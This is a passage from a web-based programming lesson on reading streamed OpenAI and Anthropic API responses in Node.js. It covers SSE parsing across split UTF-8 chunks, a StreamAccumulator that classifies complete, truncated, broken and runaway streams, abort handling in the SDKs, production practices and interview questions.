const payloadBytes = buildSseBytes(VIET_REPLY);
const SLICE_BYTES = 7; // intentionally tiny to cut inside 3-byte Vietnamese UTF-8 chars &amp; JSON lines
const totalChunks = Math.ceil(payloadBytes.length / SLICE_BYTES);

const bad = await naiveParseSse(makeFragmentedStream(payloadBytes, SLICE_BYTES));

let goodText = '';
let goodEvents = 0;
let sawDone = false;
let finishReason = null;
for await (const frame of parseSseEvents(makeFragmentedStream(payloadBytes, SLICE_BYTES))) {
  goodEvents++;
  if (frame.data === '[DONE]') {
    sawDone = true;
    continue;
  }
  const parsed = JSON.parse(frame.data);
  if (frame.event === 'error' || parsed.error) {
    throw new Error(&#96;Mid-stream SSE error: &#36;{JSON.stringify(parsed.error ?? parsed)}&#96;);
  }
  const ch = parsed.choices?.[0];
  if (ch?.delta?.content) goodText += ch.delta.content;
  if (ch?.finish_reason) finishReason = ch.finish_reason;
}

console.log(&#96;=== KIEM THU PARSER SSE VOI GOI MANG CAT VUN &#36;{SLICE_BYTES} BYTE/CHUNK ===&#96;);
console.log(&#96;Tong payload: &#36;{payloadBytes.length} bytes -&gt; cat thanh &#36;{totalChunks} TCP chunks&#96;);
console.log(&#96;1. Parser NGAY THO (khong stream:true, khong buffer):&#96;);
console.log(&#96;   parseErrors=&#36;{bad.parseErrors} | corruptedUtf8Chunks=&#36;{bad.corruptedUtf8} | recoveredChars=&#36;{bad.text.length}/&#36;{VIET_REPLY.length}&#96;);
console.log(&#96;   text="&#36;{bad.text}"&#96;);
console.log(&#96;2. Parser CHUAN (TextDecoder stream:true + frame buffer):&#96;);
console.log(&#96;   sseEvents=&#36;{goodEvents} | finish_reason=&#36;{finishReason} | sawDone=&#36;{sawDone} | exactMatch=&#36;{goodText === VIET_REPLY}&#96;);
console.log(&#96;   text="&#36;{goodText}"&#96;);</code></pre>
<div class="out">=== KIEM THU PARSER SSE VOI GOI MANG CAT VUN 7 BYTE/CHUNK ===
Tong payload: 1648 bytes -&gt; cat thanh 236 TCP chunks
1. Parser NGAY THO (khong stream:true, khong buffer):
   parseErrors=7 | corruptedUtf8Chunks=2 | recoveredChars=0/56
   text=""
2. Parser CHUAN (TextDecoder stream:true + frame buffer):
   sseEvents=15 | finish_reason=stop | sawDone=true | exactMatch=true
   text="Phòng B201 hỗ trợ mượn bộ kit ESP32 để làm đồ án SWP391."</div>

<p>That output is brutal and unforgettable: on the exact same <code>1648</code>-byte stream, the naive parser corrupted UTF-8 in <code>2</code> chunks, hit <code>7</code> JSON parse errors, and recovered <strong>0 out of 56 characters</strong>! Meanwhile, our stateful <code>parseSseEvents</code> generator (just ~40 lines of clean JavaScript) recovered <strong>100% of the Vietnamese sentence</strong> with <code>exactMatch=true</code>, <code>finish_reason=stop</code>, and <code>sawDone=true</code>. Notice also the <code>finally { reader.releaseLock(); }</code> — always release the stream reader lock cleanly even if an error interrupts the loop.</p>

<div class="callout warn"><p><strong>Two mandatory error gates when reading raw SSE with <code>fetch</code>:</strong></p>
  <ol>
    <li><strong>Before calling <code>res.body.getReader()</code> (HTTP status check):</strong> Always check <code>if (!res.ok || !res.body) { const errBody = await res.text(); throw new Error(&#96;HTTP &#36;{res.status}: &#36;{errBody}&#96;); }</code> first! When a provider rejects a request with <code>401</code> (bad key), <code>429</code> (rate limit), or <code>500</code>, it returns a normal <code>application/json</code> body with no <code>data:</code> lines and no <code>&#92;n&#92;n</code> delimiters — passing that body straight into <code>parseSseEvents</code> makes your loop exit silently with <strong>0 events</strong> and zero error!</li>
    <li><strong>After <code>HTTP 200 text/event-stream</code> headers (mid-stream SSE error frames):</strong> Once HTTP 200 headers are flushed on the wire, the server can no longer change the HTTP status code. Instead, mid-stream failures arrive inside an SSE frame — Anthropic sends <code>event: error</code> (e.g., <code>{"type":"error","error":{"type":"overloaded_error",...}}</code>) and OpenAI sends <code>data: {"error":{...}}</code>. Official SDKs detect these and throw <code>APIError</code>; in a raw <code>fetch</code> consumer, always check <code>if (frame.event === 'error' || parsed.error) throw ...</code> at Layer 4 as shown above.</li>
  </ol>
</div>

<h3>4. Reassembling chunks into a complete answer — text, tool deltas, broken streams, and attacker defenses</h3>
<p>Once you can read individual chunks reliably, a real product like <strong>LabFlow Assistant</strong> must simultaneously do two things: (1) push each text delta forward toward the user's screen (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a>), and (2) <strong>reassemble the complete response</strong> in memory so you can save a clean assistant message to PostgreSQL (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-1-cau-truc-message">Lesson 1.1</a>, <a href="/courses/llm-apps/learn?lessonSlug=llm-8-3-luu-lich-su">Lesson 8.3</a>), record real token usage, or execute a tool call.</p>
<p>Beginners assume reassembly is just <code>fullText += delta</code>. Ask four "what if" questions to see why naive concatenation breaks in production:</p>
<ol>
  <li><strong>What if the model streams a tool call instead of plain text?</strong> When tool calling is enabled (Chapter 5, <a href="/courses/llm-apps/learn?lessonSlug=llm-5-1-tool-la-gi">Lesson 5.1</a> &amp; <a href="/courses/llm-apps/learn?lessonSlug=llm-10-2-xay-dung">Lesson 10.2</a>), the JSON arguments arrive fragmented across multiple chunks — e.g. <code>{"phong"</code>, then <code>:"B201",</code>, then <code>"ca":"sa</code>, then <code>ng"}</code> (Anthropic's <code>input_json_delta</code> or OpenAI's <code>delta.tool_calls</code> items). You <strong>cannot</strong> run <code>JSON.parse()</code> on each chunk! Two key rules prevent subtle bugs: (a) always key your <code>toolBuffers</code> <code>Map</code> by the <strong><code>tc.index</code></strong> field (OpenAI) or <strong><code>ev.index</code></strong> (Anthropic) — <em>never</em> by the array position <code>i</code> in <code>delta.tool_calls</code>, because when two tools run in one turn a chunk for tool #1 arrives as a 1-element array <code>[{ index: 1, function: { arguments: '...' } }]</code> (array position <code>0</code>, slot <code>tc.index === 1</code>!); and (b) on OpenAI, <code>tc.id</code> and <code>tc.function.name</code> only appear on the <em>first</em> chunk of each <code>tc.index</code>, while subsequent chunks for that slot carry only <code>tc.function.arguments</code> (Anthropic similarly announces <code>id</code> and <code>name</code> once in <code>content_block_start</code>). Buffer fragments in the <code>Map</code> and call <code>JSON.parse()</code> once at the end — and count those JSON characters toward <code>maxChars</code> too so a runaway tool payload cannot bypass your memory cap.</li>
  <li><strong>What if the stream cuts off mid-sentence without a terminal event?</strong> Imagine a gateway overload, proxy timeout, or dropped TCP socket closes the connection after 3 words — with <em>no</em> <code>finish_reason</code>, <em>no</em> <code>[DONE]</code>, and <em>no</em> <code>message_stop</code>. A <code>for await</code> loop exits normally with no exception! If you do not track <code>sawTerminal</code>, your backend silently saves <code>"Phòng B201 đang "</code> to PostgreSQL as a finished answer, corrupting every future turn in that conversation.</li>
  <li><strong>What if the answer hit <code>max_tokens</code>?</strong> When <code>finish_reason === 'length'</code> (OpenAI) or <code>stop_reason === 'max_tokens'</code> (Anthropic) (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-2-tham-so-quan-trong">Lesson 1.2</a>), the stream ended cleanly on the wire, <em>but</em> the answer was cut short by your token ceiling. Your accumulator should classify it as <code>TRUNCATED_MAX_TOKENS</code> so the UI can warn the student or offer a "Continue" button.</li>
  <li><strong>What if a buggy model or malicious gateway streams endlessly? (Attacker &amp; resilience angle — OWASP LLM10 Unbounded Consumption)</strong> On a 6 GB RAM VPS (like cuongthai.com), an unguarded <code>fullText += delta</code> loop plus an unguarded SSE line buffer is a <strong>memory exhaustion vector</strong>. Remember from real operations that some models have ignored <code>max_tokens</code> and emitted tens of times more output than requested. Always enforce three client-side seatbelts: (a) a hard <code>maxChars</code> accumulator cap that triggers <code>AbortController.abort()</code> immediately when breached; (b) a <code>maxBufferBytes</code> limit on the raw SSE line buffer (so a hostile upstream sending gigabytes with no <code>&#92;n&#92;n</code> cannot OOM Node.js); and (c) an <strong>idle chunk timeout</strong> (watchdog timer reset on every chunk) so a frozen socket never hangs forever. Also remember: assembled LLM text is <strong>untrusted data</strong> — never render streamed HTML/Markdown straight into the DOM without sanitization (<a href="/courses/llm-apps/learn?lessonSlug=llm-7-3-loc-output">Lesson 7.3</a> and <a href="/courses/nodejs/learn?lessonSlug=nodejs-9-2-xss-va-sanitize">Node.js 9.2 — XSS &amp; sanitization</a>).</li>
</ol>

<div class="note-ct"><strong>Real production lessons from cuongthai.com:</strong>
  <ul>
    <li><strong>Incomplete terminal events happen under load:</strong> The error <code>Upstream stream ended without a terminal response event</code> actually occurred on cuongthai.com's gateway — it was nearly misdiagnosed as "this model is broken," until re-testing without an overlapping benchmark revealed that concurrent load had saturated the upstream. Having your <code>StreamAccumulator</code> explicitly detect missing terminal events lets you log and retry/flag cleanly instead of saving broken text into your database.</li>
    <li><strong>Never trust upstream <code>max_tokens</code> alone:</strong> A tested (and later removed) model ignored <code>max_tokens</code> completely and generated output dozens of times longer than requested. A client-side <code>maxChars</code> guard inside your stream reader is your last line of defense for both VPS RAM and user sanity.</li>
  </ul>
</div>

<p>Model your <code>StreamAccumulator</code> as an explicit state machine before writing code:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">STREAMING (accumulating)</div><div class="lz-nsub">Appends text deltas and tool JSON deltas per <code>index</code> (enforcing <code>maxChars</code> across <em>both</em>), records <code>input_tokens</code> on <code>message_start</code>, resets idle watchdog.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">COMPLETED (safeToPersistAsFinal = true)</div><div class="lz-nsub">Saw clean terminal event (<code>finish_reason: 'stop' | 'tool_calls'</code> on OpenAI, or <code>message_stop</code> with <code>stop_reason: 'end_turn' | 'tool_use' | 'stop_sequence'</code> on Anthropic) AND every tool JSON parsed cleanly (<code>parseError === null</code>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">TRUNCATED_MAX_TOKENS</div><div class="lz-nsub">Received <code>finish_reason: 'length'</code> or <code>stop_reason: 'max_tokens'</code>. Stream ended cleanly on wire, but answer was cut by token limit — show warning or "Continue".</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">INCOMPLETE_STREAM</div><div class="lz-nsub"><code>for await</code> ended with <code>sawTerminal === false</code> (socket dropped mid-flight, or Anthropic closed before <code>message_stop</code>). Never save as a normal final reply; mark failed/partial and alert logs.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">GUARD_ABORTED</div><div class="lz-nsub">Triggered client-side <code>maxChars</code> cap (text or tool JSON) or idle chunk timeout; immediately aborts upstream socket to protect VPS RAM and stop wasted token generation.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">CONTENT_FILTERED / TOOL_JSON_INVALID</div><div class="lz-nsub">Provider stopped with <code>finish_reason: 'content_filter'</code>, an unexpected finish reason, or any assembled tool argument failed <code>JSON.parse()</code> (<code>parseError !== null</code>). Never persist as final or execute the broken tool call.</div></div></div>
</div>

<h4>Demo 4 — Test a production StreamAccumulator across all 5 real-world stream outcomes</h4>
<p>Run <code>chay/llm-3-2-stream-api/04-bo-ghep-chunk-labflow-hoan-chinh.mjs</code>. It runs the exact same <code>StreamAccumulator</code> across five scenarios for <strong>LabFlow Assistant</strong>: (A) normal OpenAI stream, (B) Anthropic <code>tool_use</code> stream reassembling fragmented <code>input_json_delta</code> chunks into <code>{"phong":"B201","ca":"sang"}</code>, (C) <code>max_tokens</code> truncation, (D) an abrupt mid-stream TCP drop with no terminal event, and (E) a runaway stream cut by our <code>maxChars: 120</code> memory guard:</p>
<pre><code class="language-javascript">// chay/llm-3-2-stream-api/04-bo-ghep-chunk-labflow-hoan-chinh.mjs
// Demo 4: Production-grade StreamAccumulator for LabFlow Assistant that handles:
//   Case A: Normal OpenAI text stream (complete + usage)
//   Case B: Anthropic tool_use stream (reassembling partial input_json_delta fragments safely)
//   Case C: Truncated stream hitting max_tokens (finish_reason = 'length')
//   Case D: Broken stream dropping mid-flight WITHOUT terminal event (no finish_reason / no [DONE])
//   Case E: Runaway stream exceeding client-side maxChars RAM cap (defending VPS memory)
import http from 'node:http';
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const CLEAN_FINISH_REASONS = new Set(['stop', 'tool_calls', 'end_turn', 'tool_use', 'stop_sequence']);

// Reusable accumulator that turns normalized stream events into a safe DB-ready record
class StreamAccumulator {
  constructor({ maxChars = 4000 } = {}) {
    this.maxChars = maxChars;
    this.text = '';
    this.totalChars = 0; // tracks both text deltas and tool rawJson deltas against maxChars
    this.toolBuffers = new Map(); // index -&gt; { id, name, rawJson }
    this.finishReason = null;
    this.sawTerminal = false;
    this.usage = { inputTokens: 0, outputTokens: 0 };
    this.chunks = 0;
    this.abortedReason = null;
  }

  _checkMaxChars(addLen) {
    if (this.totalChars + addLen &gt; this.maxChars) {
      this.abortedReason = &#96;MAX_CHARS_EXCEEDED(&#36;{this.maxChars})&#96;;
      throw new Error(this.abortedReason);
    }
    this.totalChars += addLen;
  }

  pushText(delta) {
    if (!delta) return;
    this.chunks++;
    this._checkMaxChars(delta.length);
    this.text += delta;
  }

  pushToolStart(index, { id, name }) {
    this.toolBuffers.set(index, { id, name, rawJson: '' });
  }

  pushToolJsonDelta(index, partialJson) {
    if (!partialJson) return;
    const entry = this.toolBuffers.get(index);
    if (!entry) return;
    this.chunks++;
    this._checkMaxChars(partialJson.length);
    entry.rawJson += partialJson;
  }

  setUsage({ inputTokens, outputTokens }) {
    if (typeof inputTokens === 'number') this.usage.inputTokens = inputTokens;
    if (typeof outputTokens === 'number') this.usage.outputTokens = outputTokens;
  }

  setFinishReason(reason) {
    if (reason) this.finishReason = reason;
  }

  markTerminal(reason) {
    if (reason) this.finishReason = reason;
    this.sawTerminal = true;
  }

  finalize() {
    const toolCalls = [];
    for (const [, entry] of this.toolBuffers.entries()) {
      let parsedArgs = null;
      let parseError = null;
      try {
        parsedArgs = JSON.parse(entry.rawJson || '{}');
      } catch (err) {
        parseError = err.message;
      }
      toolCalls.push({ id: entry.id, name: entry.name, rawJson: entry.rawJson, args: parsedArgs, parseError });
    }

    const hasToolParseError = toolCalls.some((t) =&gt; t.parseError !== null);
    let status;
    if (this.abortedReason) {
      status = 'GUARD_ABORTED';
    } else if (!this.sawTerminal) {
      status = 'INCOMPLETE_STREAM';
    } else if (this.finishReason === 'length' || this.finishReason === 'max_tokens') {
      status = 'TRUNCATED_MAX_TOKENS';
    } else if (this.finishReason === 'content_filter') {
      status = 'CONTENT_FILTERED';
    } else if (hasToolParseError) {
      status = 'TOOL_JSON_INVALID';
    } else if (CLEAN_FINISH_REASONS.has(this.finishReason)) {
      status = 'COMPLETED';
    } else {
      status = 'UNEXPECTED_FINISH';
    }

    return {
      status,
      safeToPersistAsFinal: status === 'COMPLETED',
      chunks: this.chunks,
      chars: this.text.length,
      totalChars: this.totalChars,
      finishReason: this.finishReason,
      usage: this.usage,
      textPreview: this.text.slice(0, 60),
      toolCalls,
      abortedReason: this.abortedReason,
    };
  }
}

async function consumeOpenAiStream(oa, params, { maxChars = 4000, signal } = {}) {
  const acc = new StreamAccumulator({ maxChars });
  const ac = new AbortController();
  if (signal) signal.addEventListener('abort', () =&gt; ac.abort(), { once: true });

  try {
    const stream = await oa.chat.completions.create(
      { ...params, stream: true, stream_options: { include_usage: true } },
      { signal: ac.signal }
    );
    for await (const chunk of stream) {
      const choice = chunk.choices[0];
      if (choice?.delta?.content) {
        acc.pushText(choice.delta.content);
      }
      if (choice?.finish_reason) {
        acc.markTerminal(choice.finish_reason);
      }
      if (chunk.usage) {
        acc.setUsage({
          inputTokens: chunk.usage.prompt_tokens,
          outputTokens: chunk.usage.completion_tokens,
        });
      }
    }
  } catch (err) {
    if (acc.abortedReason) {
      ac.abort(); // cut upstream connection immediately after hitting RAM cap
    } else {
      throw err;
    }
  }
  return acc.finalize();
}

async function consumeAnthropicStream(an, params, { maxChars = 4000, signal } = {}) {
  const acc = new StreamAccumulator({ maxChars });
  const ac = new AbortController();
  if (signal) signal.addEventListener('abort', () =&gt; ac.abort(), { once: true });

  try {
    const stream = await an.messages.create(
      { ...params, stream: true },
      { signal: ac.signal }
    );
    for await (const ev of stream) {
      if (ev.type === 'message_start') {
        acc.setUsage({ inputTokens: ev.message.usage.input_tokens });
      } else if (ev.type === 'content_block_start' &amp;&amp; ev.content_block.type === 'tool_use') {
        acc.pushToolStart(ev.index, { id: ev.content_block.id, name: ev.content_block.name });
      } else if (ev.type === 'content_block_delta') {
        if (ev.delta.type === 'text_delta') acc.pushText(ev.delta.text);
        if (ev.delta.type === 'input_json_delta') acc.pushToolJsonDelta(ev.index, ev.delta.partial_json);
      } else if (ev.type === 'message_delta') {
        acc.setUsage({ outputTokens: ev.usage.output_tokens });
        acc.setFinishReason(ev.delta.stop_reason);
      } else if (ev.type === 'message_stop') {
        acc.markTerminal();
      }
    }
  } catch (err) {
    if (acc.abortedReason) {
      ac.abort(); // cut upstream connection immediately after hitting RAM cap
    } else {
      throw err;
    }
  }
  return acc.finalize();
}

// 1. Mock server for Cases A, C, E
const srvNormal = await batLlmGia({
  port: 18933,
  kichBan: {
    treMs: 2,
    traLoi: (msgs) =&gt; {
      const q = msgs.at(-1)?.content ?? '';
      if (q.includes('DAI')) {
        return 'Cảnh báo chạy quá giới hạn bộ nhớ: '.repeat(30);
      }
      return 'Phòng B201 mở cửa từ 07:30 đến 21:00 và có 15 bộ kit ESP32 cho sinh viên SWP391.';
    },
  },
});

// 2. Mock server for Case B (Anthropic tool_use stream)
const srvTool = await batLlmGia({
  port: 18934,
  kichBan: {
    treMs: 2,
    goiTool: () =&gt; ({ name: 'tra_phong', input: { phong: 'B201', ca: 'sang' } }),
  },
});

// 3. Raw local server for Case D: drops stream abruptly after 3 chunks WITHOUT finish_reason or [DONE]
const srvBroken = http.createServer(async (req, res) =&gt; {
  for await (const _ of req) { /* drain body */ }
  res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
  const parts = ['Phòng ', 'B201 ', 'đang '];
  for (const p of parts) {
    res.write(
      &#96;data: &#36;{JSON.stringify({
        id: 'chatcmpl-broken',
        object: 'chat.completion.chunk',
        created: 1764600000,
        model: 'MODEL_CHAT',
        choices: [{ index: 0, delta: { content: p }, finish_reason: null }],
      })}&#92;n&#92;n&#96;
    );
    await new Promise((r) =&gt; setTimeout(r, 5));
  }
  // End HTTP response abruptly with NO finish_reason and NO data: [DONE]
  res.end();
});
await new Promise((r) =&gt; srvBroken.listen(18935, '127.0.0.1', r));

const oaNormal = new OpenAI({ baseURL: srvNormal.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const anTool = new Anthropic({ baseURL: srvTool.baseURLAnthropic, apiKey: 'sk-demo', maxRetries: 0 });
const oaBroken = new OpenAI({ baseURL: 'http://127.0.0.1:18935/v1', apiKey: 'sk-demo', maxRetries: 0 });

try {
  const resA = await consumeOpenAiStream(oaNormal, {
    model: 'MODEL_CHAT',
    messages: [{ role: 'user', content: 'Giờ mở cửa B201?' }],
  });

  const resB = await consumeAnthropicStream(anTool, {
    model: 'MODEL_CHAT',
    max_tokens: 120,
    tools: [
      {
        name: 'tra_phong',
        description: 'Tra lịch trống của phòng lab',
        input_schema: {
          type: 'object',
          properties: { phong: { type: 'string' }, ca: { type: 'string' } },
          required: ['phong', 'ca'],
        },
      },
    ],
    messages: [{ role: 'user', content: 'Kiểm tra phòng B201 ca sáng' }],
  });

  const resC = await consumeOpenAiStream(oaNormal, {
    model: 'MODEL_CHAT',
    max_tokens: 8, // forces truncation (finish_reason = 'length')
    messages: [{ role: 'user', content: 'Giờ mở cửa B201?' }],
  });

  const resD = await consumeOpenAiStream(oaBroken, {
    model: 'MODEL_CHAT',
    messages: [{ role: 'user', content: 'Trạng thái B201?' }],
  });

  const resE = await consumeOpenAiStream(
    oaNormal,
    {
      model: 'MODEL_CHAT',
      messages: [{ role: 'user', content: 'Sinh chuoi DAI khong dung' }],
    },
    { maxChars: 120 }
  );

  console.log('=== KET QUA STREAM ACCUMULATOR TREN 5 TINH HUONG THAT ===');
  for (const [label, r] of [
    ['A. OpenAI Binh thuong ', resA],
    ['B. Anthropic ToolUse  ', resB],
    ['C. Cat boi max_tokens ', resC],
    ['D. Dut giua chung     ', resD],
    ['E. Vuot tran maxChars ', resE],
  ]) {
    console.log(
      &#96;&#36;{label} | status=&#36;{r.status.padEnd(20)} | saveFinal=&#36;{String(r.safeToPersistAsFinal).padEnd(5)} | finish=&#36;{String(r.finishReason).padEnd(8)} | chars=&#36;{String(r.chars).padStart(3)} | in/out=&#36;{r.usage.inputTokens}/&#36;{r.usage.outputTokens}&#96;
    );
    if (r.toolCalls.length &gt; 0) {
      console.log(&#96;   -&gt; toolCall reassembled: &#36;{r.toolCalls[0].name}(&#36;{JSON.stringify(r.toolCalls[0].args)})&#96;);
    }
    if (r.abortedReason) {
      console.log(&#96;   -&gt; guard triggered: &#36;{r.abortedReason}&#96;);
    }
  }
} finally {
  await srvNormal.dong();
  await srvTool.dong();
  await new Promise((r) =&gt; {
    srvBroken.closeAllConnections?.();
    srvBroken.close(() =&gt; r());
  });
}</code></pre>
<div class="out">=== KET QUA STREAM ACCUMULATOR TREN 5 TINH HUONG THAT ===
A. OpenAI Binh thuong  | status=COMPLETED            | saveFinal=true  | finish=stop     | chars= 80 | in/out=4/20
B. Anthropic ToolUse   | status=COMPLETED            | saveFinal=true  | finish=tool_use | chars=  0 | in/out=55/17
   -&gt; toolCall reassembled: tra_phong({"phong":"B201","ca":"sang"})
C. Cat boi max_tokens  | status=TRUNCATED_MAX_TOKENS | saveFinal=false | finish=length   | chars= 32 | in/out=4/8
D. Dut giua chung      | status=INCOMPLETE_STREAM    | saveFinal=false | finish=null     | chars= 16 | in/out=0/0
E. Vuot tran maxChars  | status=GUARD_ABORTED        | saveFinal=false | finish=null     | chars=119 | in/out=0/0
   -&gt; guard triggered: MAX_CHARS_EXCEEDED(120)</div>

<p>Read all five rows of that table carefully: Case <code>D</code> proved that even though <code>for await</code> finished with zero thrown error after <code>16</code> characters, our accumulator caught <code>sawTerminal === false</code> and returned <code>INCOMPLETE_STREAM</code> with <code>saveFinal=false</code>! Case <code>B</code> assembled four <code>input_json_delta</code> fragments (three 8-char chunks and one 4-char chunk, 28 chars total) cleanly into <code>{"phong":"B201","ca":"sang"}</code>, and Case <code>E</code> slammed the brakes at <code>119</code> chars and aborted the upstream socket before RAM could grow unbounded.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Assuming "no exception from <code>for await</code>" means "the model finished answering."</strong> When an upstream proxy or LLM gateway closes a TCP socket cleanly (<code>FIN</code>) midway through a stream, Node.js simply ends the async iterator without throwing. Without an explicit <code>sawTerminal</code> flag (<code>finish_reason</code> on OpenAI; recording <code>stop_reason</code> in <code>message_delta</code> and confirming completion only on <code>message_stop</code> on Anthropic), truncated garbage silently lands in PostgreSQL and poisons every subsequent turn of that chat.</p></div>

<h3>5. How production teams do this</h3>
<p>When you join a backend team (for OJT at FPT Software or building your own SaaS like cuongthai.com), streaming consumption is never scattered across random route handlers. Production teams standardize five practices:</p>
<ul>
  <li><strong>One internal normalized event contract:</strong> Wrap provider SDKs behind a thin adapter (<a href="/courses/llm-apps/learn?lessonSlug=llm-1-4-sdk-vs-http">Lesson 1.4</a>) that emits one uniform union type — e.g. <code>{ type: 'text', text }</code>, <code>{ type: 'tool_call', id, name, args }</code>, <code>{ type: 'usage', inputTokens, outputTokens }</code>, <code>{ type: 'done', reason }</code>. That way, switching models by task via environment variables (like cuongthai.com's task-to-model table) never touches your SSE route or React UI.</li>
  <li><strong>Two separate timeouts, never one flat timeout:</strong> A flat 15-second total timeout kills healthy 30-second answers, while a 120-second timeout leaves users staring at a dead socket for two minutes. Production clients enforce a <em>connect / first-byte timeout</em> plus a <strong>per-chunk idle timeout</strong> (e.g. abort if 15 seconds pass with zero new chunks).</li>
  <li><strong>Persist message status + actual usage:</strong> Store <code>status</code> (<code>COMPLETED</code>, <code>TRUNCATED</code>, <code>ABORTED</code>, <code>FAILED</code>) alongside <code>prompt_tokens</code> and <code>completion_tokens</code> in PostgreSQL. Log real usage from the stream's terminal event — and if a stream dies mid-flight without a usage frame, log an explicit <code>usage_missing: true</code> flag with an estimated fallback so cost dashboards catch anomalies.</li>
  <li><strong>Never expose API keys to the browser:</strong> All LLM stream calls stay strictly on your backend (Node/Express or Python/FastAPI — you will forward these chunks cleanly to browsers in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a> and wire cancellation in <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a>).</li>
  <li><strong>Prompt &amp; stream regression checks before shipping:</strong> Keep fixed test cases (including a long Vietnamese reply, a <code>max_tokens</code> cut, and a simulated mid-stream drop) in your CI test suite whenever you upgrade SDKs or swap gateway providers.</li>
</ul>

<p>Below is how the same consumer connects to a real provider on your own machine with environment variables and a per-chunk idle timeout guard <em>(illustrative production snippet — not executed here because no live API key is used during authoring; the exact same chunk-reading and <code>maxChars</code> logic ran live in Demos 2 and 4 above)</em>:</p>
<pre><code class="language-javascript">// Production snippet (Node 22+) — real provider via process.env + per-chunk idle watchdog
// (Not executed in this lesson — needs a real OPENAI_API_KEY in your environment)
import OpenAI from 'openai';

const openai = new OpenAI({
  apiKey: process.env.OPENAI_API_KEY,       // NEVER hardcode or ship to frontend
  baseURL: process.env.LLM_BASE_URL,        // optional: company gateway URL
  maxRetries: 2,
});

export async function streamWithIdleWatchdog(messages, onDelta, { idleTimeoutMs = 15000, maxChars = 16000 } = {}) {
  const ac = new AbortController();
  let abortReason = null; // store reason BEFORE abort() because SDK drops custom abort reasons
  const triggerAbort = (reason) =&gt; {
    abortReason = reason;
    ac.abort();
  };
  let idleTimer = setTimeout(() =&gt; triggerAbort('IDLE_CHUNK_TIMEOUT'), idleTimeoutMs);

  let fullText = '';
  let finishReason = null;
  let usage = null;

  try {
    const stream = await openai.chat.completions.create(
      {
        model: process.env.LLM_MODEL_CHAT,  // configured per task, not hardcoded
        messages,
        stream: true,
        stream_options: { include_usage: true },
      },
      { signal: ac.signal }
    );

    for await (const chunk of stream) {
      clearTimeout(idleTimer);
      idleTimer = setTimeout(() =&gt; triggerAbort('IDLE_CHUNK_TIMEOUT'), idleTimeoutMs);

      const choice = chunk.choices[0];
      if (choice?.delta?.content) {
        if (fullText.length + choice.delta.content.length &gt; maxChars) {
          triggerAbort('MAX_CHARS_EXCEEDED');
          break;
        }
        fullText += choice.delta.content;
        onDelta(choice.delta.content);
      }
      if (choice?.finish_reason) finishReason = choice.finish_reason;
      if (chunk.usage) usage = chunk.usage;
    }
  } catch (err) {
    // Before response headers arrive, abort() throws OpenAI.APIUserAbortError (in openai v5.23.2
    // err.name stays 'Error', so check instanceof instead of err?.name!) or AbortError;
    // after headers arrive, Stream.fromSSEResponse catches AbortError and exits for-await silently.
    const isAbort = err instanceof OpenAI.APIUserAbortError || err?.name === 'AbortError';
    if (!abortReason || !isAbort) throw err;
  } finally {
    clearTimeout(idleTimer);
  }

  return {
    fullText,
    finishReason,
    usage,
    abortReason,
    complete: !abortReason &amp;&amp; finishReason === 'stop',
  };
}</code></pre>
<div class="callout warn"><p><strong>Watch out for how official SDKs handle <code>AbortController</code>:</strong> In both <code>openai</code> v5.23.2 and <code>@anthropic-ai/sdk</code> v1.15.0, internal abort handling calls <code>controller.abort()</code> without forwarding a custom reason, and once HTTP response headers have arrived, <code>Stream.fromSSEResponse</code> catches <code>AbortError</code> and exits the <code>for await</code> loop <em>silently without throwing</em> (whereas aborting <em>before</em> headers arrive throws <code>APIUserAbortError</code>). Also note that in <code>openai</code> v5.23.2, <code>OpenAI.APIUserAbortError</code> does not override <code>this.name</code> (so <code>err.name</code> stays <code>'Error'</code>, unlike <code>@anthropic-ai/sdk</code> v1.15.0 where <code>err.name === 'APIUserAbortError'</code>). Always store your own <code>abortReason</code> variable <em>before</em> calling <code>ac.abort()</code>, check <code>err instanceof OpenAI.APIUserAbortError</code> (or <code>err instanceof Anthropic.APIUserAbortError</code>) / <code>err?.name === 'AbortError'</code> when <code>abortReason !== null</code>, and return <code>abortReason</code> so callers can distinguish an idle timeout or character cap from a mid-stream network drop.</p></div>
<p><em>Python / FastAPI note:</em> The exact same protocol rules apply on Python backends using <code>httpx</code> or the Python OpenAI/Anthropic SDKs — you will wire async streaming generators with <code>StreamingResponse</code> in <a href="/courses/llm-apps/learn?lessonSlug=llm-9-1-backend-fastapi">Lesson 9.1</a> (and explore deeper in the <a href="/courses/fastapi">FastAPI</a> course).</p>

<h3>6. What interviewers will ask</h3>
<ol>
  <li><strong>[Intern / Fresher] "When you add <code>stream: true</code> to OpenAI Chat Completions, what changes in the HTTP response — and why does calling <code>JSON.parse()</code> on every <code>data:</code> line crash at the end?"</strong>
    <ul>
      <li><em>Model answer:</em> The response changes from one <code>application/json</code> body to an open <code>text/event-stream</code> (SSE) stream of JSON chunks carrying incremental <code>choices[0].delta</code> fragments. At the end, OpenAI emits the literal non-JSON sentinel <code>data: [DONE]</code> (and if <code>include_usage: true</code> is enabled, a preceding chunk with <code>choices: []</code>), so calling <code>JSON.parse()</code> without checking for <code>[DONE]</code> throws a <code>SyntaxError</code>.</li>
      <li><em>Follow-up "why":</em> "Why does OpenAI send only <code>delta</code> instead of the full accumulated text in every chunk?" — Because sending the whole text so far on every token would turn a 500-token answer into O(N²) network bandwidth (hundreds of kilobytes for one short paragraph).</li>
